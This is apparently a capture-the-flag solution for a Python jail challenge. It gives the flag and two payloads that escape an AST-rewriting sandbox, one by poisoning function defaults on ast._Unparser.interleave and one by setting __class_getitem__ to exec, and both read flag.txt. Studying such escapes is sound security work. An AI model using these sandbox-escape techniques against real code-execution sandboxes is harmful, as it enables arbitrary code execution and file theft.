# chouf w ma touchich - solve

**Flag:** `Alphactf{your_own_ast_betrayed_you}`

Every call becomes `stub_call()`, but assignments still work. Point `stub_call` at a zero-argument gadget that runs `exec`, then let the stub fire. End each payload with an `EOF` line.

Payload 1: `ast._Unparser.interleave` with poisoned defaults:

```python
stub_import = stub_import.__globals__['ast']
stub_import._Unparser.interleave.__defaults__ = (None, None, stub_call.__builtins__['exec'], ['print(open("flag.txt").read())'])
stub_call = stub_import._Unparser.interleave
stub_call()
EOF
```

Payload 2: `__class_getitem__` set to `exec` (a subscript is not a call):

```python
__builtins__['__build_class__'] = stub_call.__builtins__['__build_class__']
__name__ = 'x'
for k in stub_call.__builtins__:
    __builtins__[k] = stub_call.__builtins__[k]
class G:
    pass
G.__class_getitem__ = stub_call.__builtins__['exec']
G['print(open("flag.txt").read())']
EOF
```
